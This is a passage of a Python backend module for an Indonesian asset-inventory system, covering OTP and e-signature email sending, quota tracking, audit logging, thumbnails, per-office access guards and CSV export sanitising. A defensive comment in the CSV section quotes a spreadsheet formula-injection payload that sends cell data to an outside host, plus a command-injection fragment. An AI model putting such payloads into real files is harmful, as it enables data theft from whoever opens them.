        logger.warning("Resend API key not configured, OTP email not sent")
        return False, ("Layanan email belum dikonfigurasi di server "
                       "(RESEND_API_KEY kosong) — hubungi administrator")
    html_content = f"""
    <div style="font-family: Arial, sans-serif; max-width: 500px; margin: 0 auto; padding: 20px;">
        <h2 style="color: #1e40af; margin-bottom: 20px;">Verifikasi Email Anda</h2>
        <p style="color: #374151; font-size: 16px;">Halo{' ' + name if name else ''},</p>
        <p style="color: #374151; font-size: 16px;">Gunakan kode OTP berikut untuk menyelesaikan registrasi akun Anda:</p>
        <div style="background: #f3f4f6; padding: 20px; text-align: center; border-radius: 8px; margin: 20px 0;">
            <span style="font-size: 32px; font-weight: bold; letter-spacing: 8px; color: #1e40af;">{otp}</span>
        </div>
        <p style="color: #6b7280; font-size: 14px;">Kode ini berlaku selama 10 menit.</p>
        <p style="color: #6b7280; font-size: 14px;">Jika Anda tidak meminta kode ini, abaikan email ini.</p>
        <hr style="border: none; border-top: 1px solid #e5e7eb; margin: 20px 0;">
        <p style="color: #9ca3af; font-size: 12px;">Sistem Inventaris Aset</p>
    </div>
    """
    # Subjek generik — JANGAN taruh OTP di subjek (tampil di pratinjau notifikasi
    # HP/lockscreen). OTP hanya di badan email.
    params = {"from": SENDER_EMAIL, "to": [email], "subject": "Kode Verifikasi OTP — Sistem Inventaris Aset", "html": html_content}
    galat = ""
    for percobaan in (1, 2):
        try:
            result = await asyncio.to_thread(resend.Emails.send, params)
            logger.info(f"OTP email sent to {email}: {result.get('id', 'unknown')}")
            await catat_email_terkirim(jenis)
            return True, ""
        except Exception as e:
            galat = str(e)
            logger.error(f"Failed to send OTP email to {email} (percobaan {percobaan}): {galat}")
            g = galat.lower()
            # Resend menolak karena kuota email tercapai → rekam sinyal otomatis.
            lk = _deteksi_kuota_email(galat)
            if lk:
                await catat_kuota_email_tercapai(lk, galat)
                return False, (
                    f"Kuota email {lk} Resend tercapai — email tidak terkirim. "
                    "Pantau di Pengaturan › Sistem › Pemantauan Email, atau tunggu "
                    "reset periode berikutnya.")
            # Galat konfigurasi PASTI — jangan buang waktu coba ulang.
            if ("testing email" in g or "verify a domain" in g
                    or "not verified" in g or "own email address" in g):
                return False, (
                    "Domain PENGIRIM email belum terverifikasi — SENDER_EMAIL "
                    f"saat ini '{SENDER_EMAIL}' (alamat uji Resend hanya bisa "
                    "mengirim ke email pemilik akun Resend). Administrator perlu "
                    "menyetel domain terverifikasi di pengaturan server")
            if "api key" in g or "unauthorized" in g or "401" in g:
                return False, ("Kunci API layanan email tidak valid — "
                               "administrator perlu memeriksa RESEND_API_KEY di server")
            await asyncio.sleep(1.5)
    return False, (f"Gagal mengirim email ({galat[:120]}) — coba beberapa saat "
                   "lagi atau hubungi administrator")

# --- Pemantauan kuota email Resend ---------------------------------------
# Plan gratis Resend: 100 email/hari & 3000 email/bulan. Batas DISIMPAN sebagai
# setelan (bukan konstanta mati) supaya bisa diubah admin bila Resend mengubah
# ketentuan di kemudian hari — dinamis tanpa deploy. Selain itu, penolakan
# "kuota tercapai" dari Resend sendiri direkam sebagai sinyal OTOMATIS bila
# limit berubah/tercapai. Penghitungan pakai kalender UTC agar selaras dengan
# reset kuota harian Resend (tengah malam UTC).
RESEND_LIMIT_HARIAN_DEFAULT = 100
RESEND_LIMIT_BULANAN_DEFAULT = 3000


def _periode_email(now=None):
    """(kunci_hari 'YYYY-MM-DD', kunci_bulan 'YYYY-MM') dalam UTC."""
    now = now or datetime.now(timezone.utc)
    return now.strftime("%Y-%m-%d"), now.strftime("%Y-%m")


def _deteksi_kuota_email(pesan: str):
    """Klasifikasi apakah galat Resend = kuota email tercapai (harian/bulanan).
    Membedakan dari rate-limit per-detik (2 req/s) yang BUKAN kuota kirim.
    Kembalikan 'harian' | 'bulanan' | None."""
    g = str(pesan or "").lower()
    ada_kuota = ("quota" in g or "limit" in g or "you have reached" in g
                 or "exceeded" in g)
    if not ada_kuota:
        return None
    # Rate-limit throughput (req/detik) — abaikan, bukan kuota kirim harian.
    if ("too many requests" in g or "rate limit" in g or "per second" in g) \
            and "day" not in g and "month" not in g and "quota" not in g:
        return None
    if "month" in g:
        return "bulanan"
    if "day" in g or "daily" in g:
        return "harian"
    # Pesan kuota tanpa satuan jelas → anggap harian (batas yang lebih dulu kena).
    return "harian"


async def catat_email_terkirim(jenis: str, status: str = "terkirim"):
    """Catat 1 email yang MELEWATI Resend (atomik $inc) untuk pemantauan kuota.
    Dihitung per HARI & per BULAN (UTC), dipecah per jenis (otp_registrasi/
    otp_reset/esign/…) dan per status. Best-effort: kegagalan pencatatan tak
    boleh menggagalkan pengiriman email."""
    try:
        hari, bulan = _periode_email()
        jns = (str(jenis or "lainnya").strip() or "lainnya").replace(".", "_")
        st = "terkirim" if status == "terkirim" else "gagal"
        for lingkup, kunci in (("harian", hari), ("bulanan", bulan)):
            await db.email_usage.update_one(
                {"lingkup": lingkup, "periode": kunci},
                {"$inc": {"total": 1, f"per_jenis.{jns}": 1,
                          f"per_status.{st}": 1},
                 "$set": {"updated_at": datetime.now(timezone.utc)}},
                upsert=True)
    except Exception as e:
        logger.warning(f"catat_email_terkirim gagal: {e}")


async def catat_kuota_email_tercapai(lingkup: str, pesan: str = ""):
    """Rekam bahwa Resend SENDIRI menolak karena kuota tercapai (harian/
    bulanan) — sinyal OTOMATIS bila ketentuan limit berubah dari pihak Resend.
    Disimpan di doc config; indikator menampilkannya bila masih dalam periode."""
    try:
        if lingkup not in ("harian", "bulanan"):
            return
        await db.email_usage.update_one(
            {"lingkup": "config", "periode": "config"},
            {"$set": {f"kuota_tercapai.{lingkup}": {
                "pada": datetime.now(timezone.utc).isoformat(),
                "pesan": str(pesan or "")[:200]}}},
            upsert=True)
        logger.warning(f"Resend menolak — kuota {lingkup} tercapai: {str(pesan)[:120]}")
    except Exception:
        pass


async def send_esign_email(email: str, nama: str, judul: str, link: str,
                           jenis: str = "esign") -> bool:
    """Kirim link tanda tangan elektronik ke penanda tangan (best-effort —
    gagal kirim TIDAK menggagalkan pembuatan permintaan; link tetap bisa
    dibagikan manual/WA)."""
    if not RESEND_API_KEY or not str(email or "").strip():
        return False
    from xml.sax.saxutils import escape as _e
    html_content = f"""
    <div style="font-family: Arial, sans-serif; max-width: 520px; margin: 0 auto; padding: 20px;">
        <h2 style="color: #1e40af; margin-bottom: 16px;">Permintaan Tanda Tangan Elektronik</h2>
        <p style="color: #374151; font-size: 15px;">Yth. <b>{_e(str(nama or ''))}</b>,</p>
        <p style="color: #374151; font-size: 15px;">Mohon berkenan menandatangani secara elektronik dokumen:</p>
        <div style="background: #f3f4f6; padding: 14px 18px; border-radius: 8px; margin: 14px 0;">
            <b style="color: #111827; font-size: 15px;">{_e(str(judul or ''))}</b>
        </div>
        <p style="margin: 22px 0; text-align: center;">
            <a href="{_e(str(link))}" style="background: #1d4ed8; color: #ffffff; text-decoration: none;
               padding: 12px 26px; border-radius: 8px; font-size: 15px; font-weight: bold;">
               Tanda Tangani Sekarang</a>
        </p>
        <p style="color: #6b7280; font-size: 13px;">Tautan bersifat pribadi &amp; sekali pakai, berlaku 14 hari.
        Bila tombol tidak berfungsi, salin tautan berikut ke peramban:<br/>
        <span style="word-break: break-all; color: #1d4ed8;">{_e(str(link))}</span></p>
        <hr style="border: none; border-top: 1px solid #e5e7eb; margin: 18px 0;">
        <p style="color: #9ca3af; font-size: 12px;">AMAN — Aplikasi Manajemen Aset &amp; BMN</p>
    </div>
    """
    params = {"from": SENDER_EMAIL, "to": [str(email).strip()],
              "subject": f"Permintaan Tanda Tangan Elektronik — {str(judul or '')[:80]}",
              "html": html_content}
    try:
        result = await asyncio.to_thread(resend.Emails.send, params)
        logger.info(f"E-sign email sent to {email}: {result.get('id', 'unknown')}")
        await catat_email_terkirim(jenis)
        return True
    except Exception as e:
        logger.error(f"Failed to send e-sign email to {email}: {e}")
        lk = _deteksi_kuota_email(str(e))
        if lk:
            await catat_kuota_email_tercapai(lk, str(e))
        return False


# --- Netralisasi sel ekspor (injeksi formula) ---
# Berkas ekspor AMAN dikirim keluar: ke KPKNL, ke auditor, ke satker lain.
# Yang membukanya adalah Excel/LibreOffice di komputer ORANG LAIN — jadi risiko
# ini berpindah tangan, bukan tinggal di server kita.
#
# Excel memperlakukan isi sel yang diawali `=`, `+`, `-`, `@`, tab, atau CR
# sebagai RUMUS, dan itu tetap berlaku meski selnya dikutip di CSV. Satu nilai
# seperti `=WEBSERVICE("https://x/?d="&A2)` di kolom Supplier berubah menjadi
# rumus hidup yang menarik isi sel lain lalu mengirimkannya keluar.
#
# Untuk XLSX cukup mematikan `strings_to_formulas` di tingkat workbook. CSV
# tidak punya sakelar seperti itu — teksnya harus dinetralkan sendiri.
_AWALAN_BERBAHAYA = ("=", "+", "-", "@", "\t", "\r")

# Angka biasa DIKECUALIKAN. Tanpa pengecualian ini setiap nilai negatif
# (mis. koreksi nilai perolehan "-1500000") ikut berawalan kutip dan berubah
# jadi teks di Excel — kolom yang seharusnya bisa dijumlahkan auditor jadi
# rusak. Yang berbahaya adalah `-1+1+cmd|...`, bukan `-1500000`.
_POLA_ANGKA = re.compile(r"^[+-]?\d+(?:[.,]\d+)?$")


def netralkan_sel_csv(nilai) -> str:
    """Nilai apa adanya, dengan kutip tunggal di depan bila Excel akan
    membacanya sebagai rumus.

    Kutip tunggal adalah penanda "perlakukan sebagai teks" milik Excel sendiri:
    ia TIDAK ikut tampil di sel, hanya terlihat di formula bar. Jadi tampilan
    bagi pembaca tetap sama, tetapi rumusnya mati.
    """
    s = "" if nilai is None else str(nilai)
    if s[:1] in _AWALAN_BERBAHAYA and not _POLA_ANGKA.match(s):
        return "'" + s
    return s


def sel_csv(nilai) -> str:
    """Satu sel CSV siap pakai: dinetralkan, lalu dikutip dengan benar.

    Kutip di dalam nilai DIGANDAKAN (aturan CSV), bukan ditukar jadi apostrof.
    Penukaran diam-diam mengubah data pengguna: aset bernama `Meja "Jati"`
    dulu terekspor sebagai `Meja 'Jati'` dan perubahan itu tak pernah bisa
    dikembalikan saat diimpor ulang.
    """
    return '"' + netralkan_sel_csv(nilai).replace('"', '""') + '"'


# --- Audit Logging ---
# Semua field skalar registry (kini termasuk asset_code & eselon1/eselon2 yang
# dulu terlewat dari audit) + stiker_photo_index yang dilacak sebagai nilai.
TRACKED_FIELDS = [*SCALAR_FIELD_NAMES, "stiker_photo_index"]
TRACKED_COUNT_FIELDS = ["photos", "document_checklist"]

def nama_pelaku(user: dict) -> str:
    """Identitas pelaku untuk kolom `username` di jejak audit.

    SELALU nama tampilan bila ada, alamat login hanya sebagai cadangan. Ini
    penting karena satu permintaan bisa menulis lebih dari satu baris jejak
    (mis. simpan aset + penempatan denah otomatis): kalau jalur yang satu
    memakai `name` dan jalur yang lain memakai `username`, satu orang muncul
    dengan dua ejaan berbeda di panel Riwayat dan terbaca seolah dua pelaku.
    Custody (`oleh`/`ditandai_oleh` pada riwayat lokasi) TIDAK memakai ini —
    di sana alamat login memang sengaja disimpan sebagai identitas tetap."""
    u = user or {}
    return str(u.get("name") or u.get("username") or "").strip()


async def log_audit(action: str, activity_id: str, asset_id: str = "", asset_code: str = "", asset_name: str = "", username: str = "system", changes: list = None, detail: str = "", nup: str = "", kode_satker: str = "", *, strict: bool = False):
    # kode_satker (opsional): log SISTEM tanpa activity_id (mis. kejadian
    # kartu pegawai) tetap bisa dibatasi & dilihat per satker di halaman
    # audit — tanpa ini log ber-activity_id "" tak terlihat siapa pun.
    entry = {
        "id": str(uuid.uuid4()), "action": action, "activity_id": activity_id,
        "asset_id": asset_id, "asset_code": asset_code, "nup": nup,
        "asset_name": asset_name, "username": username,
        "changes": changes or [], "detail": detail, "kode_satker": kode_satker,
        "timestamp": datetime.now(timezone.utc).isoformat()
    }
    try:
        await db.audit_logs.insert_one(entry)
    except Exception as e:
        logger.error(f"Failed to write audit log: {e}")
        if strict:
            raise

def compute_changes(old_doc: dict, new_data: dict) -> list:
    changes = []
    for field in TRACKED_FIELDS:
        old_val = str(old_doc.get(field, "") or "")
        new_val = str(new_data.get(field, "") or "")
        if old_val != new_val:
            changes.append({"field": field, "from": old_val, "to": new_val})
    for field in TRACKED_COUNT_FIELDS:
        old_list = old_doc.get(field, []) or []
        new_list = new_data.get(field, []) or []
        old_count = len(old_list) if isinstance(old_list, list) else 0
        new_count = len(new_list) if isinstance(new_list, list) else 0
        if field == "photos":
            # GridFS-first: dokumen bersih menyimpan photos=[] — jumlah nyata
            # ada di photo_gridfs_ids (payload klien tetap kirim array foto).
            old_g = old_doc.get("photo_gridfs_ids") or []
            new_g = new_data.get("photo_gridfs_ids") or []
            old_count = len([x for x in old_g if x]) or old_count
            new_count = len([x for x in new_g if x]) or new_count
            if old_count != new_count:
                changes.append({"field": "photos", "from": f"{old_count} foto", "to": f"{new_count} foto"})
        elif field == "document_checklist":
            # Track completion changes (checking/unchecking a document) even when
            # the number of checklist items is unchanged.
            old_checked = sum(1 for d in old_list if isinstance(d, dict) and d.get("checked", False))
            new_checked = sum(1 for d in new_list if isinstance(d, dict) and d.get("checked", False))
            if old_checked != new_checked:
                changes.append({"field": "document_checklist", "from": f"{old_checked} dok selesai", "to": f"{new_checked} dok selesai"})
    return changes

# --- Thumbnail Generation ---
def _prepare_image(image_data: Optional[str]):
    """Decode base64 image data and return PIL Image in RGB mode."""
    image_bytes = decode_data_url(image_data)
    if not image_bytes:
        return None
    img = PILImage.open(io.BytesIO(image_bytes))
    if img.mode in ('RGBA', 'P', 'LA'):
        background = PILImage.new('RGB', img.size, (255, 255, 255))
        if img.mode == 'P':
            img = img.convert('RGBA')
        background.paste(img, mask=img.split()[-1] if img.mode == 'RGBA' else None)
        img = background
    elif img.mode != 'RGB':
        img = img.convert('RGB')
    return img

def create_thumbnail(image_data: Optional[str], size: int = 100, quality: int = 70) -> Optional[str]:
    """Thumbnail base64 inline dalam format **WebP** (data-URI ``image/webp``).

    WebP ~25-35% lebih kecil dari JPEG pada kualitas setara → hemat payload
    base64 di daftar/snapshot offline & penyimpanan dokumen pada skala jutaan
    aset. WebP didukung penuh browser modern (Android Chrome, iOS Safari 14+)
    dan PIL (laporan/ekspor mendekode via PIL). Endpoint penyajian byte thumbnail
    mendeteksi tipe via magic-byte (_tebak_media_type), jadi WebP tersaji benar.
    method=6 = kompresi terbaik (thumbnail kecil → biaya CPU dapat diabaikan).
    """
    try:
        img = _prepare_image(image_data)
        if not img:
            return None
        img.thumbnail((size, size))
        buffer = io.BytesIO()
        img.save(buffer, format="WEBP", quality=quality, method=6)
        buffer.seek(0)
        thumb_base64 = base64.b64encode(buffer.getvalue()).decode('utf-8')
        return f"data:image/webp;base64,{thumb_base64}"
    except Exception as e:
        logger.error(f"Thumbnail generation error: {e}")
        return None

def create_gallery_thumbnail(image_data: Optional[str]) -> Optional[str]:
    """Generate a 256x256 WebP thumbnail for gallery view."""
    return create_thumbnail(image_data, size=256, quality=65)

# Domain options stay import-compatible without duplicating their values.
from asset_options import (
    VALID_INVENTORY_STATUSES,
    VALID_CONDITIONS,
    VALID_STATUSES,
    VALID_STIKER_STATUSES,
    VALID_STIKER_SIZES,
    VALID_KLASIFIKASI,
    VALID_SUB_KLASIFIKASI_PENCATATAN,
    VALID_SUB_KLASIFIKASI_LAINNYA,
    SUB_KLASIFIKASI_DITAWARKAN,
    SUB_KLASIFIKASI_LAWAS,
    VALID_SUB_KLASIFIKASI_ALL,
    VALID_TEMUAN_PENCATATAN,
)


# ── Penanda tangan dokumen resmi (temuan review #26 — satu resolver lintas modul) ──

async def status_kepegawaian_by_nip(nip, kode_satker: str = "") -> str:
    """Kode status kepegawaian ("pns"/"non_asn"/...) seseorang per NIP —
    registry pejabat dulu, lalu Master Pegawai; "" bila tak ditemukan.
    Dipakai aturan privasi blok TTD: Non-ASN tidak dicetak NIP/NIK-nya.

    `kode_satker` (opsional) membatasi lookup ke satker penerbit dokumen
    (+ entri era-lama tanpa kode) — di DB multi-satker, NIP kembar di satker
    lain tak boleh menentukan status yang dicetak dokumen satker ini."""
    n = str(nip or "").strip()
    if not n or set(n) <= set(".-_ "):
        return ""
    q_scope = _q_pejabat_satker(kode_satker)
    for koleksi in (db.pejabat, db.pegawai):
        doc = await koleksi.find_one(
            {"nip": n, **q_scope}, {"_id": 0, "status_kepegawaian": 1})
        if doc and str(doc.get("status_kepegawaian") or "").strip():
            return str(doc["status_kepegawaian"]).strip()
    # Orang luar (PGW-06): direktori bersama, tanpa scope satker. Pihak ketiga
    # selalu non_asn, jadi NIK-nya tidak tercetak di blok tanda tangan.
    doc = await db.pegawai_luar.find_one(
        {"nip": n}, {"_id": 0, "status_kepegawaian": 1})
    if doc and str(doc.get("status_kepegawaian") or "").strip():
        return str(doc["status_kepegawaian"]).strip()
    return ""


def _q_pejabat_satker(kode_satker: str = "") -> dict:
    """Query registry `pejabat` ter-scope satker untuk resolver penanda tangan.

    Isolasi M-SCOPE lanjutan (langkah 2 setelah pejabat membawa kode_satker):
    dokumen resmi satker ini hanya boleh ditandatangani pejabat satker ini
    (atau pejabat era-lama tanpa kode). `kode_satker` kosong → query kosong =
    SEMUA pejabat (perilaku lama, aman-mundur untuk super-admin/lintas-satker
    & deployment satker-tunggal). MURNI."""
    kode = str(kode_satker or "").strip()
    return {"kode_satker": {"$in": [kode, "", None]}} if kode else {}


async def resolve_penandatangan_kpb(settings, per_iso=None, kode_satker=""):
    """Penanda tangan **Kuasa Pengguna Barang** untuk dokumen resmi.

    SATU resolver untuk semua modul (dulu 5 modul membaca setelan kasatker
    langsung sehingga KPB dari registry pejabat tidak muncul): KPB aktif dari
    registry `pejabat` pada tanggal dokumen (`per_iso`), fallback setelan
    laporan (kasatker). Kembalikan {nama, nip, jabatan, status_kepegawaian,
    sumber}.

    `kode_satker` (opsional) membatasi kandidat KPB ke satker penerbit dokumen
    (+ pejabat era-lama tanpa kode) agar KPB satker lain tak ikut terpilih di
    DB multi-satker; kosong = semua pejabat (perilaku lama).
    """
    from pejabat_utils import penandatangan_kpb
    # Default tanggal = hari ini (temuan #41: tanpa tanggal, rentang berlaku
    # SK pejabat tidak dicek sehingga pejabat kedaluwarsa bisa terpilih).
    per_iso = per_iso or datetime.now(timezone.utc).date().isoformat()
    pejabat_list = await db.pejabat.find(
        _q_pejabat_satker(kode_satker), {"_id": 0}).to_list(2000)
    kpb = penandatangan_kpb(settings or {}, pejabat_list, per_iso)
    # Fallback setelan tidak membawa status — lengkapi via lookup NIP agar
    # aturan Non-ASN tetap berlaku bila orangnya terdaftar di master.
    if not kpb.get("status_kepegawaian"):
        kpb["status_kepegawaian"] = await status_kepegawaian_by_nip(
            kpb.get("nip"), kode_satker=kode_satker)
    return kpb


async def resolve_pejabat_peran(peran, per_iso=None, kode_satker=""):
    """Pejabat aktif pemegang `peran` (mis. 'pengurus_barang') pada tanggal
    `per_iso` (default hari ini) dari registry pejabat — None bila belum ada.

    `kode_satker` (opsional) membatasi kandidat ke satker penerbit dokumen
    (+ era-lama tanpa kode); kosong = semua pejabat (perilaku lama)."""
    from pejabat_utils import pejabat_aktif_untuk_peran
    per_iso = per_iso or datetime.now(timezone.utc).date().isoformat()
    pejabat_list = await db.pejabat.find(
        _q_pejabat_satker(kode_satker), {"_id": 0}).to_list(2000)
    return pejabat_aktif_untuk_peran(pejabat_list, peran, per_iso)


# ============================================================================
# ISOLASI DATA PER-SATKER (M-SCOPE, multi-satker DB bersama)
# ============================================================================

def kode_satker_user(user) -> str:
    """Kode satker yang mengikat user; '' = lintas-satker (super-admin/pusat)."""
    return str((user or {}).get("kode_satker") or "").strip()


async def id_kegiatan_satker(kode: str) -> list:
    """Seluruh id kegiatan milik satu satker — dipakai memfilter koleksi
    turunan yang berelasi lewat activity_id (aset dkk.)."""
    return [a["id"] async for a in db.inventory_activities.find(
        {"kode_satker": kode}, {"_id": 0, "id": 1})]


async def scope_query_kegiatan(user, query=None) -> dict:
    """Sisipkan filter kode_satker ke query kegiatan bila user terikat satker."""
    q = dict(query or {})
    kode = kode_satker_user(user)
    if kode:
        q["kode_satker"] = kode
    return q


async def scope_query_aset(user, query=None) -> dict:
    """Sisipkan filter activity_id ∈ kegiatan-satker ke query aset bila user
    terikat satker. Bila query sudah menunjuk activity_id tertentu, cukup
    biarkan — pemeriksaan kepemilikan kegiatan dilakukan guard terpisah."""
    q = dict(query or {})
    kode = kode_satker_user(user)
    if not kode or "activity_id" in q:
        return q
    q["activity_id"] = {"$in": await id_kegiatan_satker(kode)}
    return q


async def pastikan_akses_kegiatan(user, activity) -> None:
    """403 bila user terikat satker lain dari kegiatan ini. Kegiatan tanpa
    kode_satker (data era lama) dianggap terbuka."""
    from fastapi import HTTPException
    kode = kode_satker_user(user)
    milik = str((activity or {}).get("kode_satker") or "").strip()
    if kode and milik and milik != kode:
        raise HTTPException(
            status_code=403,
            detail=f"Data milik satker {milik} — akun Anda terikat satker {kode}")


async def pastikan_akses_kegiatan_id(user, activity_id: str) -> None:
    """Varian by-id: no-op untuk user lintas-satker / id kosong.

    FAIL-CLOSED bila kegiatan induk TIDAK DITEMUKAN (REVIEW-9 R15). Dulu
    kegiatan hilang berarti guard lolos diam-diam, sehingga aset "yatim"
    (activity_id menunjuk kegiatan yang sudah dihapus) dapat dibaca/diubah
    lintas satker — kepemilikannya justru TIDAK BISA dipastikan, jadi menolak
    adalah sikap yang benar. Super-admin (kode kosong) sudah keluar lebih awal,
    sehingga pemulihan data yatim tetap mungkin.
    """
    from fastapi import HTTPException

    if not kode_satker_user(user) or not str(activity_id or "").strip():
        return
    act = await db.inventory_activities.find_one(
        {"id": activity_id}, {"_id": 0, "kode_satker": 1})
    if not act:
        raise HTTPException(
            status_code=403,
            detail=("Kegiatan induk data ini tidak ditemukan sehingga "
                    "kepemilikan satkernya tak dapat dipastikan — hubungi "
                    "super-admin untuk merapikan data yatim ini"))
    await pastikan_akses_kegiatan(user, act)


async def pastikan_akses_aset(user, asset) -> None:
    """Guard aset lewat kegiatan induknya (asset.activity_id)."""
    if not kode_satker_user(user):
        return
    aset = asset or {}
    if aset.get("activity_id"):
        await pastikan_akses_kegiatan_id(user, aset["activity_id"])
    elif aset.get("id"):
        # Transfer masuk dibukukan langsung, tanpa kegiatan induk.
        asal = await db.assets.find_one(
            {"id": aset["id"], "activity_id": "", "perolehan_transfer.tiket_id": {"$exists": True}},
            {"kode_satker": 1})
        if asal:
            await pastikan_akses_dok_satker(user, asal)


def scope_query_field_satker(user, query=None, field="kode_satker") -> dict:
    """Filter koleksi yang MEMBAWA kode_satker langsung di dokumennya
    (persediaan, PSP, idle, …): user terikat melihat dokumen satkernya +
    dokumen ERA LAMA tanpa kode (kosong/None/tak ada — $in dengan None juga
    cocok untuk field yang hilang); user lintas-satker melihat semua."""
    q = dict(query or {})
    kode = kode_satker_user(user)
    if kode:
        q[field] = {"$in": [kode, "", None]}
    return q


async def kode_satker_efektif_dari_aset(user, asset_ids) -> str:
    """Stempel `kode_satker` efektif untuk dokumen yang merujuk aset (PSP,
    tiket idle/proses, BAST): kode user bila terikat satker; bila user
    LINTAS-SATKER (super-admin pusat tanpa Satker Aktif) diderivasi dari
    kegiatan induk aset pertama yang punya kode.

    Tanpa derivasi ini dokumen buatan super-admin terstempel "" — dan karena
    `scope_query_field_satker` sengaja meloloskan "" (data era lama), dokumen
    itu tampil di register SEMUA satker (kebocoran yang dilaporkan pemilik
    pada halaman aset pemegang / PSP). "" tetap mungkin hanya bila aset-aset
    yang dirujuk pun tak berkegiatan/berkode — data yatim yang memang perlu
    dirapikan (lihat scripts/backfill_kode_satker_dokumen.py)."""
    kode = kode_satker_user(user)
    if kode:
        return kode
    for aid in asset_ids or []:
        a = await db.assets.find_one(
            {"id": str(aid or "")}, {"_id": 0, "activity_id": 1})
        act_id = str((a or {}).get("activity_id") or "").strip()
        if not act_id:
            continue
        act = await db.inventory_activities.find_one(
            {"id": act_id}, {"_id": 0, "kode_satker": 1})
        k = str((act or {}).get("kode_satker") or "").strip()
        if k:
            return k
    return ""


async def pastikan_akses_dok_satker(user, doc, field="kode_satker") -> None:
    """403 bila dokumen terikat satker LAIN (field terisi & berbeda).
    Dokumen era lama tanpa kode tetap terbuka — konsisten dengan kegiatan."""
    from fastapi import HTTPException
    kode = kode_satker_user(user)
    milik = str((doc or {}).get(field) or "").strip()
    if kode and milik and milik != kode:
        raise HTTPException(
            status_code=403,
            detail=f"Data milik satker {milik} — akun Anda terikat satker {kode}")


async def pengaturan_kop(activity=None, kode_satker=""):
    """Setelan kop EFEKTIF untuk laporan sebuah kegiatan: report_settings
    global di-overlay kop MASTER SATKER (field non-kosong menimpa) berdasar
    `kode_satker` kegiatan. Tanpa kode satker → setelan global apa adanya."""
    from satker_utils import gabung_kop
    settings = await db.report_settings.find_one({"type": "global"}, {"_id": 0}) or {}
    # Tanggal BA kegiatan mengalahkan tanggal laporan global, supaya sampul dan
    # seluruh bagian LHI bertanggal sama dengan Berita Acaranya.
    tanggal_ba = str((activity or {}).get("tanggal_berita_acara") or "").strip()[:10]
    if tanggal_ba:
        settings["tanggal_laporan"] = tanggal_ba
    kode = str(kode_satker or (activity or {}).get("kode_satker") or "").strip()
    if not kode:
        return settings
    satker = await db.satker.find_one({"kode_satker": kode}, {"_id": 0})
    return gabung_kop(settings, satker) if satker else settings


async def eselon_satker(kode_satker: str = "") -> int:
    """Tingkat eselon yang diduduki satker `kode_satker` — 1 bila tak diatur.

    SATU pembaca untuk seluruh modul. Nilainya menentukan di tingkat mana
    pohon unit kerja satker itu berakar, dan dua tempat yang membacanya
    sendiri-sendiri akan melahirkan validasi yang menerima unit lalu layar
    yang menolak menampilkannya.
    """
    from organisasi_utils import level_akar
    kode = str(kode_satker or "").strip()
    if not kode:
        return level_akar(None)
    doc = await db.satker.find_one({"kode_satker": kode},
                                   {"_id": 0, "eselon_satker": 1})
    return level_akar((doc or {}).get("eselon_satker"))


async def ambang_kapitalisasi() -> dict:
    """Ambang kapitalisasi PMK 181 EFEKTIF: default digabung override setelan
    admin (dokumen `report_settings {type: "kapitalisasi"}`, field `ambang`).
    Dipakai seluruh laporan pembukuan (DBKP/LBKP/Posisi) agar satker dengan
    kebijakan ambang berbeda tak perlu ubah kode."""
    from pembukuan_utils import gabung_ambang
    doc = await db.report_settings.find_one(
        {"type": "kapitalisasi"}, {"_id": 0, "ambang": 1}) or {}
    return gabung_ambang(doc.get("ambang"))


async def ambil_ttd_img(file_id):
    """Bytes gambar TTD digital (PNG transparan) dari GridFS — None bila
    kosong/gagal. Dipakai menyematkan tanda tangan ke blok TTD PDF."""
    fid = str(file_id or "").strip()
    if not fid:
        return None
    try:
        return await get_document_from_gridfs(fid)
    except Exception:
        return None


async def blok_ttd_kpb(settings, per_iso=None, kode_satker=""):
    """Entri `_signature_block` "Kuasa Pengguna Barang" (dengan baris tempat/
    tanggal titik-titik) — nama/NIP dari registry pejabat, fallback setelan.
    Penandatangan Non-ASN: baris NIP/NIK TIDAK dicetak (privasi).
    `kode_satker` membatasi KPB ke satker penerbit (kosong = semua, lama)."""
    from pegawai_utils import baris_identitas_ttd
    from pejabat_utils import jabatan_kapasitas_kpb
    kpb = await resolve_penandatangan_kpb(settings, per_iso, kode_satker)
    return {'pre': ['.................., .......................'],
            'header': f"{jabatan_kapasitas_kpb(kpb)},",
            'nama': kpb["nama"],
            'ttd_img': await ambil_ttd_img(kpb.get("ttd_file_id")),
            'after': baris_identitas_ttd(
                kpb["nip"], kpb.get("status_kepegawaian"))}


def nama_file_disposition(filename, fallback="dokumen"):
    """Nama file AMAN untuk header Content-Disposition (cegah header/response
    splitting): buang CR/LF/kutip/`;`/pemisah path, batasi panjang. MURNI."""
    import re as _re
    nama = _re.sub(r'[\r\n"\\/;]+', "_", str(filename or "").strip())
    nama = nama[:120].strip() or fallback
    return nama


# Magic byte per ekstensi gambar (deteksi spoofing tipe upload).
_MAGIC_GAMBAR = {
    ".jpg": (b"\xff\xd8\xff",), ".jpeg": (b"\xff\xd8\xff",),
    ".png": (b"\x89PNG\r\n\x1a\n",),
    ".webp": (b"RIFF",),   # + "WEBP" di offset 8 (dicek terpisah)
    ".gif": (b"GIF87a", b"GIF89a"),
}


def cek_magic_gambar(data: bytes, ext: str) -> bool:
    """True bila `data` cocok magic byte untuk ekstensi gambar `ext`
    (atau ext bukan gambar yang dikenal → dianggap lolos, dicek terpisah).
    MURNI."""
    sigs = _MAGIC_GAMBAR.get(str(ext or "").lower())
    if not sigs:
        return True
    ok = any(data[:len(s)] == s for s in sigs)
    if ext.lower() == ".webp":
        return ok and data[8:12] == b"WEBP"
    return ok


async def catat_mutasi_bmn(entri: dict):
    """Tulis satu entri jurnal `mutasi_bmn` (Buku Barang, G7) — BEST-EFFORT:
    entri tak valid / gagal tulis hanya di-log, TIDAK menggagalkan transaksi
    modul pemanggil (jurnal = pencatatan turunan, bukan gerbang)."""
    import uuid as _uuid
    from datetime import datetime as _dt, timezone as _tz
    try:
        from mutasi_bmn_utils import validate_entri_mutasi
        errs = validate_entri_mutasi(entri)
        if errs:
            logger.warning("catat_mutasi_bmn dilewati: %s", "; ".join(errs))
            return False
        # Guard jurnal ganda (REVIEW-9 R3): transaksi ber-ref_id identik
        # (aset + kode transaksi + dokumen sumber sama) tidak ditulis dua
        # kali — retry idempoten & alur revert-lalu-terminal-lagi aman.
        ref = str(entri.get("ref_id") or "").strip()
        if ref:
            sudah = await db.mutasi_bmn.find_one(
                {"asset_id": entri.get("asset_id"),
                 "kode_transaksi": str(entri.get("kode_transaksi") or "").strip(),
                 "ref_id": ref, **({"baris_sumber": entri["baris_sumber"]} if "baris_sumber" in entri else {})}, {"_id": 1})
            if sudah:
                logger.info("catat_mutasi_bmn dilewati (sudah tercatat): "
